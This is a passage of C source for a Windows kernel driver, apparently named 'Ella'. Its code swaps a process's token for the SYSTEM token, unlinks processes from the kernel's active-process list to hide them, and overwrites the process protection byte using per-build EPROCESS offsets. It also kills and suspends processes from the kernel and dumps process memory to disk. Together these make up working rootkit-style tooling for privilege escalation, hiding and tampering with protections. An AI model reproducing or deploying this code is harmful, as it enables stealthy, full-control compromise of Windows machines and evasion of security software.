    return RtlEqualUnicodeString(&t, &c, TRUE);
}
static VOID SafeDelaySeconds(LONG s) {
    LARGE_INTEGER d; d.QuadPart = -(LONGLONG)s * 10 * 1000 * 1000LL;
    KeDelayExecutionThread(KernelMode, FALSE, &d);
}
static VOID SafeDelayMs(LONG ms) {
    LARGE_INTEGER d; d.QuadPart = -(LONGLONG)ms * 10 * 1000LL;
    KeDelayExecutionThread(KernelMode, FALSE, &d);
}
static VOID BeginInternalRegOp(VOID) {
    g_InternalRegOpTid = (LONG)(ULONG_PTR)PsGetCurrentThreadId();
    InterlockedIncrement(&g_InternalRegOp);
}
static VOID EndInternalRegOp(VOID) {
    InterlockedDecrement(&g_InternalRegOp);
    if (InterlockedCompareExchange(&g_InternalRegOp, 0, 0) == 0)
        g_InternalRegOpTid = 0;

}
static BOOLEAN IsInternalRegOp(VOID) {
    return InterlockedCompareExchange(&g_InternalRegOp, 0, 0) != 0 &&
        g_InternalRegOpTid == (LONG)(ULONG_PTR)PsGetCurrentThreadId();
}

/* ================================================================== */
/* Offsets                                                             */
/* ================================================================== */

/* ---- sanity helpers ---------------------------------------------- */
static BOOLEAN TokenFieldLooksSane(ULONG_PTR Raw) {
    ULONG_PTR p = Raw & ~0x7ULL;
    return (p >= 0xFFFF800000000000ULL) && ((p & 0x7) == 0);
}
static BOOLEAN ListEntryLooksSane(ULONG_PTR F, ULONG_PTR B) {
    if (F < 0xFFFF800000000000ULL || B < 0xFFFF800000000000ULL) return FALSE;
    if ((F & 0x7) || (B & 0x7)) return FALSE;
    return TRUE;
}

/* _PS_PROTECTION is one UCHAR: Type(3) | Audit(1) | Signer(4).
 * Signer is 0..6 on all shipping builds; anything >6 is implausible. */
static BOOLEAN ProtectionByteLooksSane(UCHAR v) {
    UCHAR signer = (v >> 4) & 0x0F;
    return signer <= 6;
}

/* Safe kernel U8 read. Replace body with your own primitive if you have one. */
static BOOLEAN ReadKernelU8(PVOID addr, PUCHAR out) {
    __try {
        *out = *(volatile UCHAR*)addr;
        return TRUE;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        return FALSE;
    }
}

/* ================================================================== */
/* Token                                                               */
/* ================================================================== */
static ULONG_PTR ValidateTokenOffset(ULONG_PTR off) {
    if (!off) return 0;
    __try {
        ULONG_PTR raw = *(ULONG_PTR*)((PUCHAR)PsInitialSystemProcess + off);
        if (TokenFieldLooksSane(raw)) return off;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { return 0; }
    return 0;
}
static ULONG_PTR g_CachedTokenOffset = 0;
static ULONG     g_CachedBuild = 0;
static ULONG_PTR LookupTokenOffset(ULONG B, PBOOLEAN F) {
    if (g_CachedBuild == B && g_CachedTokenOffset) { *F = TRUE; return g_CachedTokenOffset; }
    *F = TRUE;
    ULONG_PTR r = 0;
    if (B >= 26100) {                       /* Win11 24H2 / 25H2 / 26H2 */
        static const ULONG_PTR c[] = { 0x248, 0x4b8, 0x4c8, 0x360, 0x4c0 };
        for (ULONG i = 0; i < ARRAYSIZE(c); i++) { ULONG_PTR v = ValidateTokenOffset(c[i]); if (v) { r = v; break; } }
        if (!r) { *F = FALSE; return 0; }
    }
    else if (B >= 22000) r = 0x4b8;         /* Win11 21H2 / 22H2 / 23H2 */
    else if (B >= 19041) {                  /* Win10 20H1..22H2 */
        static const ULONG_PTR cands[] = { 0x4b8, 0x4b0, 0x4c0, 0x4c8, 0x4a8 };
        for (ULONG i = 0; i < ARRAYSIZE(cands); i++) { ULONG_PTR v = ValidateTokenOffset(cands[i]); if (v) { r = v; break; } }
        if (!r) { *F = FALSE; return 0; }
    }
    else if (B >= 18362)   r = 0x360;       /* Win10 19H1 / 19H2 */
    else if (B >= 17763)   r = 0x358;       /* Win10 1809 */
    else if (B >= 17134)   r = 0x358;       /* Win10 1803 */
    else if (B >= 15063)   r = 0x358;       /* Win10 1703 / 1709 */
    else { *F = FALSE; return 0; }
    g_CachedBuild = B; g_CachedTokenOffset = r;
    return r;
}

/* ================================================================== */
/* ActiveProcessLinks                                                  */
/* ================================================================== */
static ULONG_PTR LookupActiveLinksOffset(ULONG B, PBOOLEAN F) {
    *F = TRUE;
    if (B >= 26100) return 0x1d8;           /* Win11 24H2 / 25H2 / 26H2 */
    if (B >= 22000) return 0x448;           /* Win11 21H2 / 22H2 / 23H2 */
    if (B >= 19041) return 0x448;           /* Win10 20H1..22H2 */
    if (B >= 18362) return 0x2f0;           /* Win10 19H1 / 19H2 */
    if (B >= 17763) return 0x2e8;           /* Win10 1809 (README) — see note */
    if (B >= 17134) return 0x2e8;           /* Win10 1803 */
    if (B >= 15063) return 0x2e8;           /* Win10 1703 / 1709 */
    if (B >= 14393) return 0x2f0;           /* Win10 1607 */
    if (B >= 10240) return 0x2f0;           /* Win10 1507 / 1511 */
    *F = FALSE; return 0;
}

/* ================================================================== */
/* Protection                                                          */
/* ================================================================== */

/* Candidate offsets per build family. First entry is the "preferred" value;
 * the scanner probes all of them and the hardcoded fallback uses [0]. */
typedef struct _PROT_CANDIDATES {
    const ULONG* offsets;
    ULONG        count;
} PROT_CANDIDATES;

static const ULONG g_ProtCand_26100[] = { 0x5FA };              /* Win11 24H2 / 25H2 / 26H2 */
static const ULONG g_ProtCand_19041[] = { 0x87A };              /* Win10 20H1..22H2, Win11 21H2..23H2 */
static const ULONG g_ProtCand_18362[] = { 0x6CA, 0x6FA };       /* Win10 19H1 / 19H2 — ambiguous */
static const ULONG g_ProtCand_15063[] = { 0x6CA };              /* Win10 1703 / 1709 / 1803 / 1809 */
static const ULONG g_ProtCand_14393[] = { 0x6C2 };              /* Win10 1607 */
static const ULONG g_ProtCand_10586[] = { 0x6B2 };              /* Win10 1511 */
static const ULONG g_ProtCand_10240[] = { 0x6AA };              /* Win10 1507 */

static BOOLEAN GetProtectionCandidates(ULONG B, PROT_CANDIDATES* out) {
    if (B >= 26100) { out->offsets = g_ProtCand_26100; out->count = 1; return TRUE; }
    if (B >= 19041) { out->offsets = g_ProtCand_19041; out->count = 1; return TRUE; }
    if (B >= 18362) { out->offsets = g_ProtCand_18362; out->count = 2; return TRUE; }  /* 18362..19040 */
    if (B >= 15063) { out->offsets = g_ProtCand_15063; out->count = 1; return TRUE; }
    if (B >= 14393) { out->offsets = g_ProtCand_14393; out->count = 1; return TRUE; }
    if (B >= 10586) { out->offsets = g_ProtCand_10586; out->count = 1; return TRUE; }
    if (B >= 10240) { out->offsets = g_ProtCand_10240; out->count = 1; return TRUE; }
    return FALSE;
}

/*
 * Dynamic scanner.
 *
 * For each candidate offset, read one byte from PsInitialSystemProcess + off
 * and check it looks like a _PS_PROTECTION. To reduce false positives, also
 * walk one entry of ActiveProcessLinks and require the same offset to look
 * sane on a second process (the first non-System process we can reach).
 *
 * Returns the first candidate that passes; 0 on failure.
 */
static ULONG ScanProtectionOffset(PVOID eprocess, const PROT_CANDIDATES* c,
    ULONG_PTR activeLinksOff) {
    /* second process for cross-check (optional) */
    PVOID second = NULL;
    if (activeLinksOff) {
        __try {
            LIST_ENTRY* le = (LIST_ENTRY*)((PUCHAR)eprocess + activeLinksOff);
            LIST_ENTRY* next = le->Flink;
            if (next && (ULONG_PTR)next >= 0xFFFF800000000000ULL) {
                /* ActiveProcessLinks is embedded; back out the same offset */
                second = (PVOID)((PUCHAR)next - activeLinksOff);
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) { second = NULL; }
    }

    for (ULONG i = 0; i < c->count; i++) {
        UCHAR v1;
        if (!ReadKernelU8((PUCHAR)eprocess + c->offsets[i], &v1)) continue;
        if (!ProtectionByteLooksSane(v1)) continue;

        if (second) {
            UCHAR v2;
            if (!ReadKernelU8((PUCHAR)second + c->offsets[i], &v2)) continue;
            if (!ProtectionByteLooksSane(v2)) continue;
        }
        return c->offsets[i];
    }
    return 0;
}

/* Hardcoded fallback: version table only. */
static BOOLEAN LookupProtectionOffsets(ULONG B, PULONG pP) {
    PROT_CANDIDATES c;
    if (!GetProtectionCandidates(B, &c)) return FALSE;
    *pP = c.offsets[0];   /* preferred value */
    return TRUE;
}

/*
 * Primary entry point: try the dynamic scanner first (using PsInitialSystemProcess
 * and one neighbour for cross-check), then fall back to the version table.
 *
 * activeLinksOff must be the value from LookupActiveLinksOffset(); pass 0 to
 * skip the cross-check.
 */
static BOOLEAN ResolveProtectionOffset(ULONG B, ULONG_PTR activeLinksOff, PULONG pOut) {
    PROT_CANDIDATES c;
    if (!GetProtectionCandidates(B, &c)) return FALSE;

    /* dynamic first */
    ULONG hit = ScanProtectionOffset(PsInitialSystemProcess, &c, activeLinksOff);
    if (hit) { *pOut = hit; return TRUE; }

    /* hardcoded fallback */
    *pOut = c.offsets[0];
    return TRUE;
}

static BOOLEAN ProtectionOffsetsSupported(ULONG B) { return B >= 10240; }

/* ================================================================== */
/* Protection                                                          */
/* ================================================================== */
static NTSTATUS SetProtection(HANDLE Pid, UCHAR Value) {
    RTL_OSVERSIONINFOW osv = { sizeof(osv) }; RtlGetVersion(&osv);
    if (!ProtectionOffsetsSupported(osv.dwBuildNumber)) return STATUS_NOT_SUPPORTED;

    BOOLEAN f = FALSE;
    ULONG_PTR linksOff = LookupActiveLinksOffset(osv.dwBuildNumber, &f);
    ULONG po = 0;
    if (!ResolveProtectionOffset(osv.dwBuildNumber, f ? linksOff : 0, &po))
        return STATUS_NOT_SUPPORTED;

    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    /* Sanity: confirm the byte we're about to write looks like protection. */
    UCHAR old = *((PUCHAR)proc + po);
    if (!ProtectionByteLooksSane(old)) {
        ELLA_LOG("[Ella] SetProtection: offset 0x%X looks wrong (0x%02X), refusing\n", po, old);
        ObDereferenceObject(proc);
        return STATUS_NOT_SUPPORTED;
    }

    *((PUCHAR)proc + po) = Value;
    ELLA_LOG("[Ella] SetProtection pid=%p value=0x%02X off=0x%X\n", Pid, Value, po);
    ObDereferenceObject(proc);
    return STATUS_SUCCESS;

}
static NTSTATUS GetProtection(HANDLE Pid, PUCHAR pValue) {
    RTL_OSVERSIONINFOW osv = { sizeof(osv) }; RtlGetVersion(&osv);
    if (!ProtectionOffsetsSupported(osv.dwBuildNumber)) return STATUS_NOT_SUPPORTED;

    BOOLEAN f = FALSE;
    ULONG_PTR linksOff = LookupActiveLinksOffset(osv.dwBuildNumber, &f);
    ULONG po = 0;
    if (!ResolveProtectionOffset(osv.dwBuildNumber, f ? linksOff : 0, &po))
        return STATUS_NOT_SUPPORTED;

    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &proc);
    if (!NT_SUCCESS(st)) return st;
    *pValue = *((PUCHAR)proc + po);
    ObDereferenceObject(proc);
    return STATUS_SUCCESS;
}
/* ================================================================== */
/* PspActiveProcessLock resolution                                     */
/* ================================================================== */
#define PSP_ACTIVE_PROCESS_LOCK_19045  0xBD9600

typedef struct _RTL_PROCESS_MODULE_INFORMATION_X {
    HANDLE Section; PVOID MappedBase; PVOID ImageBase;
    ULONG ImageSize; ULONG Flags; USHORT LoadOrderIndex, InitOrderIndex, LoadCount, OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION_X, * PRTL_PROCESS_MODULE_INFORMATION_X;
typedef struct _RTL_PROCESS_MODULES_X {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION_X Modules[1];
} RTL_PROCESS_MODULES_X, * PRTL_PROCESS_MODULES_X;

static PVOID GetNtoskrnlBaseAndSize(PULONG pSize) {
    if (pSize) *pSize = 0;
    ULONG size = 0;
    ZwQuerySystemInformation(SystemModuleInformation, NULL, 0, &size);
    if (size == 0) return NULL;
    PRTL_PROCESS_MODULES_X mods = (PRTL_PROCESS_MODULES_X)ExAllocatePoolWithTag(NonPagedPool, size, 'moE2');
    if (!mods) return NULL;
    PVOID base = NULL;
    if (NT_SUCCESS(ZwQuerySystemInformation(SystemModuleInformation, mods, size, &size))
        && mods->NumberOfModules > 0) {
        base = mods->Modules[0].ImageBase;
        if (pSize) *pSize = mods->Modules[0].ImageSize;
    }
    ExFreePoolWithTag(mods, 'moE2');
    return base;
}
static PEX_PUSH_LOCK ResolveActiveProcessLock(VOID) {
    RTL_OSVERSIONINFOW osv = { sizeof(osv) }; RtlGetVersion(&osv);
    ULONG_PTR offset = 0;
    switch (osv.dwBuildNumber) {
    case 19045: offset = PSP_ACTIVE_PROCESS_LOCK_19045; break;
    default:
        ELLA_LOG("[Ella] No verified PspActiveProcessLock for build %lu\n", osv.dwBuildNumber);
        return NULL;
    }
    ULONG ntsize = 0;
    PVOID base = GetNtoskrnlBaseAndSize(&ntsize);
    if (!base) return NULL;
    if (ntsize && offset >= ntsize) return NULL;
    PEX_PUSH_LOCK lock = (PEX_PUSH_LOCK)((PUCHAR)base + offset);
    __try {
        volatile ULONG_PTR v = *(volatile ULONG_PTR*)lock;
        if ((v & 0xFFFF800000000000ULL) != 0 &&
            (v & 0xFFFF800000000000ULL) != 0xFFFF800000000000ULL) {
            return NULL;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { return NULL; }
    ELLA_LOG("[Ella] PspActiveProcessLock resolved at %p (build %lu)\n", lock, osv.dwBuildNumber);
    return lock;
}
static PEX_PUSH_LOCK EnsureLockResolved(VOID) {
    PEX_PUSH_LOCK existing = (PEX_PUSH_LOCK)InterlockedCompareExchangePointer(
        (PVOID volatile*)&g_PspActiveProcessLock, NULL, NULL);
    if (existing) return existing;
    PEX_PUSH_LOCK resolved = ResolveActiveProcessLock();
    if (!resolved) return NULL;
    PEX_PUSH_LOCK winner = (PEX_PUSH_LOCK)InterlockedCompareExchangePointer(
        (PVOID volatile*)&g_PspActiveProcessLock, resolved, NULL);
    return winner ? winner : resolved;
}

/* ================================================================== */
/* Target tracking                                                     */
/* ================================================================== */
static VOID SetProtectedTarget(HANDLE Pid) {
    LONGLONG ct = 0;
    if (Pid) {
        PEPROCESS p = NULL;
        if (!NT_SUCCESS(PsLookupProcessByProcessId(Pid, &p))) Pid = NULL;
        else { ct = PsGetProcessCreateTimeQuadPart(p); ObDereferenceObject(p); }
    }
    KIRQL irql;
    KeAcquireSpinLock(&g_ProtectedLock, &irql);
    g_ProtectedPid = Pid; g_ProtectedCreateTime = ct;
    KeReleaseSpinLock(&g_ProtectedLock, irql);
}
static BOOLEAN IsProtectedTarget(PEPROCESS P) {
    KIRQL irql;
    KeAcquireSpinLock(&g_ProtectedLock, &irql);
    HANDLE pid = g_ProtectedPid; LONGLONG ct = g_ProtectedCreateTime;
    KeReleaseSpinLock(&g_ProtectedLock, irql);
    if (!pid || PsGetProcessId(P) != pid) return FALSE;
    if (ct && PsGetProcessCreateTimeQuadPart(P) != ct) return FALSE;
    return TRUE;
}
static BOOLEAN HiddenAdd(HANDLE Pid) {
    LONGLONG ct = 0;
    PEPROCESS p = NULL;
    if (NT_SUCCESS(PsLookupProcessByProcessId(Pid, &p))) {
        ct = PsGetProcessCreateTimeQuadPart(p);
        ObDereferenceObject(p);
    }
    KIRQL i; BOOLEAN ok = FALSE;
    KeAcquireSpinLock(&g_HiddenLock, &i);
    for (int k = 0; k < ELLA_MAX_HIDDEN; k++) {
        if (!g_Hidden[k].Active) {
            g_Hidden[k].Pid = Pid;
            g_Hidden[k].CreateTime = ct;
            g_Hidden[k].Active = TRUE;
            ok = TRUE; break;
        }
    }
    KeReleaseSpinLock(&g_HiddenLock, i);
    return ok;
}

static VOID HiddenRemove(HANDLE Pid) {
    KIRQL i;
    KeAcquireSpinLock(&g_HiddenLock, &i);
    for (int k = 0; k < ELLA_MAX_HIDDEN; k++) {
        if (g_Hidden[k].Active && g_Hidden[k].Pid == Pid) {
            g_Hidden[k].Active = FALSE; break;
        }
    }
    KeReleaseSpinLock(&g_HiddenLock, i);
}

/* ================================================================== */
/* Token save/restore                                                  */
/* ================================================================== */
static PACCESS_TOKEN FindSavedToken(HANDLE Pid) {
    PACCESS_TOKEN r = NULL; KIRQL i;
    KeAcquireSpinLock(&g_SavedTokensLock, &i);
    for (int k = 0; k < 64; k++) if (g_SavedTokens[k].Pid == Pid) { r = g_SavedTokens[k].OldToken; break; }
    KeReleaseSpinLock(&g_SavedTokensLock, i);
    return r;
}
static BOOLEAN SaveToken(HANDLE Pid, PACCESS_TOKEN T) {
    KIRQL i; BOOLEAN ok = FALSE;
    KeAcquireSpinLock(&g_SavedTokensLock, &i);
    for (int k = 0; k < 64; k++) if (!g_SavedTokens[k].Pid) {
        g_SavedTokens[k].Pid = Pid; g_SavedTokens[k].OldToken = T; ok = TRUE; break;
    }
    KeReleaseSpinLock(&g_SavedTokensLock, i);
    return ok;
}
static PACCESS_TOKEN RemoveSavedToken(HANDLE Pid) {
    PACCESS_TOKEN r = NULL; KIRQL i;
    KeAcquireSpinLock(&g_SavedTokensLock, &i);
    for (int k = 0; k < 64; k++) if (g_SavedTokens[k].Pid == Pid) {
        r = g_SavedTokens[k].OldToken;
        g_SavedTokens[k].Pid = NULL; g_SavedTokens[k].OldToken = NULL; break;
    }
    KeReleaseSpinLock(&g_SavedTokensLock, i);
    return r;
}

/* ================================================================== */
/* Elevate / de-elevate                                                */
/* ================================================================== */
static NTSTATUS ElevateProcess(HANDLE Pid) {
    RTL_OSVERSIONINFOW osv = { sizeof(osv) }; RtlGetVersion(&osv);
    BOOLEAN f; ULONG_PTR off = LookupTokenOffset(osv.dwBuildNumber, &f);
    if (!f) {
        ELLA_LOG("[Ella] Elevate pid=%p: no token offset for build %lu\n", Pid, osv.dwBuildNumber);
        return STATUS_NOT_SUPPORTED;
    }
    if (!Pid || Pid == (HANDLE)4) return STATUS_INVALID_PARAMETER;
    if (FindSavedToken(Pid)) {
        ELLA_LOG("[Ella] Elevate pid=%p: already elevated (saved token exists)\n", Pid);
        return STATUS_SUCCESS;
    }
    PEPROCESS t = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &t);
    if (!NT_SUCCESS(st)) return st;
    PEPROCESS sys = PsInitialSystemProcess;
    ULONG_PTR* tP = (ULONG_PTR*)((PUCHAR)t + off);
    ULONG_PTR* sP = (ULONG_PTR*)((PUCHAR)sys + off);
    ULONG_PTR rT = *tP, rS = *sP;
    ELLA_LOG("[Ella] Elevate pid=%p: off=0x%llX rT=0x%llX rS=0x%llX\n",
        Pid, (unsigned long long)off,
        (unsigned long long)rT, (unsigned long long)rS);
    if (!TokenFieldLooksSane(rT) || !TokenFieldLooksSane(rS)) {
        ELLA_LOG("[Ella] Elevate pid=%p: sanity check FAILED, refusing swap\n", Pid);
        ObDereferenceObject(t); return STATUS_NOT_SUPPORTED;
    }
    PACCESS_TOKEN oldT = (PACCESS_TOKEN)(rT & ~0x7ULL);
    PACCESS_TOKEN sysT = (PACCESS_TOKEN)(rS & ~0x7ULL);
    if (oldT == sysT) {
        ELLA_LOG("[Ella] Elevate pid=%p: already SYSTEM token\n", Pid);
        ObDereferenceObject(t); return STATUS_SUCCESS;
    }
    ObReferenceObject(sysT);
    ObReferenceObject(oldT);
    if (!SaveToken(Pid, oldT)) {
        ObDereferenceObject(oldT); ObDereferenceObject(sysT); ObDereferenceObject(t);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    *tP = (rS & ~0x7ULL) | (rT & 0x7ULL);
    ELLA_LOG("[Ella] Elevate pid=%p: swapped to 0x%llX\n", Pid, (unsigned long long) * tP);

    /* The ObDereferenceObject(oldT) line was removed here. SaveToken holds the ref. */

    ObDereferenceObject(t);
    return STATUS_SUCCESS;
}
static NTSTATUS DeElevateProcess(HANDLE Pid) {
    RTL_OSVERSIONINFOW osv = { sizeof(osv) }; RtlGetVersion(&osv);
    BOOLEAN f; ULONG_PTR off = LookupTokenOffset(osv.dwBuildNumber, &f);
    if (!f) return STATUS_NOT_SUPPORTED;
    PACCESS_TOKEN s = RemoveSavedToken(Pid);
    if (!s) return STATUS_NOT_FOUND;
    PEPROCESS t = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &t);
    if (!NT_SUCCESS(st)) { ObDereferenceObject(s); return st; }
    ULONG_PTR* tP = (ULONG_PTR*)((PUCHAR)t + off);
    ULONG_PTR rCur = *tP, rSave = (ULONG_PTR)s;
    if (!TokenFieldLooksSane(rCur)) { ObDereferenceObject(s); ObDereferenceObject(t); return STATUS_NOT_SUPPORTED; }
    ObReferenceObject((PVOID)(rSave & ~0x7ULL));
    *tP = (rSave & ~0x7ULL) | (rCur & 0x7ULL);
    ObDereferenceObject((PVOID)(rCur & ~0x7ULL));
    ObDereferenceObject(s); ObDereferenceObject(t);
    return STATUS_SUCCESS;
}

/* ================================================================== */
/* Hide                                                                */
/* ================================================================== */
static NTSTATUS HideProcessInternal(HANDLE Pid, BOOLEAN Hide) {
    RTL_OSVERSIONINFOW osv = { sizeof(osv) }; RtlGetVersion(&osv);
    BOOLEAN f; ULONG_PTR off = LookupActiveLinksOffset(osv.dwBuildNumber, &f);
    if (!f) return STATUS_NOT_SUPPORTED;
    if (!Pid || Pid == (HANDLE)4) return STATUS_INVALID_PARAMETER;
    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &proc);
    if (!NT_SUCCESS(st)) return st;
    PLIST_ENTRY links = (PLIST_ENTRY)((PUCHAR)proc + off);
    if (!ListEntryLooksSane((ULONG_PTR)links->Flink, (ULONG_PTR)links->Blink)) {
        ELLA_LOG("[Ella] Hide pid=%p: list entry looks wrong, skipping\n", Pid);
        ObDereferenceObject(proc); return STATUS_NOT_SUPPORTED;
    }
    PEX_PUSH_LOCK lock = EnsureLockResolved();
    if (lock) ExAcquirePushLockExclusive(lock);
    else      KeEnterCriticalRegion();
    if (Hide) {
        if (links->Flink != links && links->Blink != links) {
            links->Blink->Flink = links->Flink;
            links->Flink->Blink = links->Blink;
            links->Flink = links->Blink = links;
        }
    }
    else {
        PLIST_ENTRY sl = (PLIST_ENTRY)((PUCHAR)PsInitialSystemProcess + off);
        if (ListEntryLooksSane((ULONG_PTR)sl->Flink, (ULONG_PTR)sl->Blink)) {
            links->Flink = sl->Flink;
            links->Blink = sl;
            sl->Flink->Blink = links;
            sl->Flink = links;
        }
        else st = STATUS_UNSUCCESSFUL;
    }
    if (lock) ExReleasePushLockExclusive(lock);
    else      KeLeaveCriticalRegion();
    ELLA_LOG("[Ella] Hide pid=%p: %s (st=0x%X, lock=%p)\n",
        Pid, Hide ? "hidden" : "unhidden", st, lock);
    ObDereferenceObject(proc);
    return st;
}
/* ================================================================== */
/* Suspend / resume / kill                                             */
/* ================================================================== */
static NTSTATUS SuspendProcessKernel(HANDLE Pid) {
    if (!Pid || Pid == (HANDLE)4) return STATUS_INVALID_PARAMETER;

    PEPROCESS t = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &t);
    if (!NT_SUCCESS(st)) return st;

    NTSTATUS callSt = STATUS_PROCEDURE_NOT_FOUND;   // pointer not resolved
    if (g_PsSuspendProcess) callSt = g_PsSuspendProcess(t);

    ObDereferenceObject(t);
    return callSt;
}

static NTSTATUS ResumeProcessKernel(HANDLE Pid) {
    if (!Pid || Pid == (HANDLE)4) return STATUS_INVALID_PARAMETER;

    PEPROCESS t = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &t);
    if (!NT_SUCCESS(st)) return st;

    NTSTATUS callSt = STATUS_PROCEDURE_NOT_FOUND;
    if (g_PsResumeProcess) callSt = g_PsResumeProcess(t);

    ObDereferenceObject(t);
    return callSt;
}

static NTSTATUS KillProcessKernel(HANDLE Pid) {
    if (!Pid || Pid == (HANDLE)4) return STATUS_INVALID_PARAMETER;

    PEPROCESS t = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &t);
    if (!NT_SUCCESS(st)) return st;

    HANDLE h = NULL;
    st = ObOpenObjectByPointer(t, OBJ_KERNEL_HANDLE, NULL,
        PROCESS_TERMINATE, *PsProcessType,
        KernelMode, &h);
    if (NT_SUCCESS(st)) {
        st = ZwTerminateProcess(h, STATUS_CANCELLED);
        ZwClose(h);
    }

    ObDereferenceObject(t);
    return st;
}

/* ================================================================== */
/* Process flags                                                       */
/* ================================================================== */
static ULONG GetProcessFlagsInternal(HANDLE Pid) {
    ULONG flags = 0;
    PEPROCESS p = NULL;
    if (!NT_SUCCESS(PsLookupProcessByProcessId(Pid, &p))) return 0;

    RTL_OSVERSIONINFOW osv = { sizeof(osv) };
    RtlGetVersion(&osv);

    /* ---- HIDDEN: ActiveProcessLinks self-loop ---- */
    BOOLEAN f = FALSE;
    ULONG_PTR linksOff = LookupActiveLinksOffset(osv.dwBuildNumber, &f);
    if (f && linksOff) {
        __try {
            PLIST_ENTRY l = (PLIST_ENTRY)((PUCHAR)p + linksOff);
            if (ListEntryLooksSane((ULONG_PTR)l->Flink, (ULONG_PTR)l->Blink) &&
                l->Flink == l && l->Blink == l) {
                flags |= PFLAG_HIDDEN;
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            /* offset wrong for this build; leave flag clear */
        }
    }

    /* ---- PROTECTED: _PS_PROTECTION byte ---- */
    ULONG po = 0;
    BOOLEAN lf = FALSE;
    ULONG_PTR lo = LookupActiveLinksOffset(osv.dwBuildNumber, &lf);
    if (ResolveProtectionOffset(osv.dwBuildNumber, lf ? lo : 0, &po) && po) {
        __try {
            UCHAR v = *((volatile UCHAR*)p + po);
            if (v != 0 && ProtectionByteLooksSane(v)) flags |= PFLAG_PROTECTED;
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
        }
    }

    /* ---- ELEVATED: token == SYSTEM token ---- */
    BOOLEAN f2 = FALSE;
    ULONG_PTR toff = LookupTokenOffset(osv.dwBuildNumber, &f2);
    if (f2 && toff) {
        __try {
            ULONG_PTR rt = *(ULONG_PTR*)((PUCHAR)p + toff);
            ULONG_PTR rs = *(ULONG_PTR*)((PUCHAR)PsInitialSystemProcess + toff);
            if (TokenFieldLooksSane(rt) && TokenFieldLooksSane(rs) &&
                (rt & ~0x7ULL) == (rs & ~0x7ULL)) {
                flags |= PFLAG_ELEVATED;
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
        }
    }

    ObDereferenceObject(p);
    return flags;
}

/* ================================================================== */
/* Dump                                                                */
/* ================================================================== */
static BOOLEAN PathIsSafe(PCWSTR Path) {
    if (!Path) return FALSE;
    static const WCHAR pfx[] = L"\\??\\C:\\ProgramData\\Dumps";
    size_t pl = KWcsLen(pfx), pathLen = KWcsLen(Path);
    if (pathLen < pl) return FALSE;
    for (size_t i = 0; i < pl; i++) {
        WCHAR a = Path[i], b = pfx[i];
        if (a >= L'a' && a <= L'z') a = a - L'a' + L'A';
        if (b >= L'a' && b <= L'z') b = b - L'a' + L'A';
        if (a != b) return FALSE;
    }
    for (size_t i = 0; i + 1 < pathLen; i++)
        if (Path[i] == L'.' && Path[i + 1] == L'.') return FALSE;
    for (size_t i = 0; i < pathLen; i++)
        if (Path[i] == L'\t' || Path[i] == L'\n' || Path[i] == L'\r') return FALSE;
    for (size_t i = pl; i < pathLen; i++)
        if (Path[i] == L':') return FALSE;
    if (pathLen > pl) {
        WCHAR last = Path[pathLen - 1];
        if (last == L'.' || last == L' ') return FALSE;
    }
    return TRUE;
}
static NTSTATUS DumpProcess(HANDLE Pid, PCWSTR OutPathNt, PREGION_RANGE Regions, ULONG RegionCount) {
    if (!PathIsSafe(OutPathNt)) return STATUS_ACCESS_DENIED;
    EnsureDirKernel(L"\\??\\C:\\ProgramData\\Dumps");
    if (RegionCount > 0x10000) return STATUS_INVALID_PARAMETER;
    LONGLONG total = 0;
    for (ULONG i = 0; i < RegionCount; i++) total += (LONGLONG)Regions[i].Size;
    if (total > ELLA_DUMP_MAX_BYTES) return STATUS_QUOTA_EXCEEDED;
    PEPROCESS target = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &target);
    if (!NT_SUCCESS(st)) return st;
    HANDLE hFile = NULL;
    UNICODE_STRING path; RtlInitUnicodeString(&path, OutPathNt);
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &path, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    IO_STATUS_BLOCK iosb = { 0 };
    st = ZwCreateFile(&hFile, FILE_WRITE_DATA | SYNCHRONIZE, &oa, &iosb,
        NULL, FILE_ATTRIBUTE_NORMAL, 0, FILE_OVERWRITE_IF,
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_OPEN_REPARSE_POINT, NULL, 0);
    if (!NT_SUCCESS(st)) { ObDereferenceObject(target); return st; }
    LONGLONG written = 0;
    for (ULONG r = 0; r < RegionCount; r++) {
        ULONG_PTR addr = Regions[r].Base;
        SIZE_T rem = Regions[r].Size;
        while (rem > 0) {
            SIZE_T chunk = rem > 0x10000 ? 0x10000 : rem;
            if (written + (LONGLONG)chunk > ELLA_DUMP_MAX_BYTES) { st = STATUS_QUOTA_EXCEEDED; goto done; }
            PVOID buf = ExAllocatePoolWithTag(NonPagedPool, chunk, 'pmuD');
            if (!buf) { st = STATUS_INSUFFICIENT_RESOURCES; goto done; }
            SIZE_T copied = 0;
            NTSTATUS cs = MmCopyVirtualMemory(target, (PVOID)addr, PsGetCurrentProcess(), buf, chunk, KernelMode, &copied);
            if (NT_SUCCESS(cs) && copied > 0) {
                ZwWriteFile(hFile, NULL, NULL, NULL, &iosb, buf, (ULONG)copied, NULL, NULL);
                written += (LONGLONG)copied;
            }
            ExFreePoolWithTag(buf, 'pmuD');
            addr += chunk; rem -= chunk;
        }
    }
done:
    ZwClose(hFile); ObDereferenceObject(target);
    return st;
}


typedef struct _HYPERVISOR_INFO {
    ULONG Present;
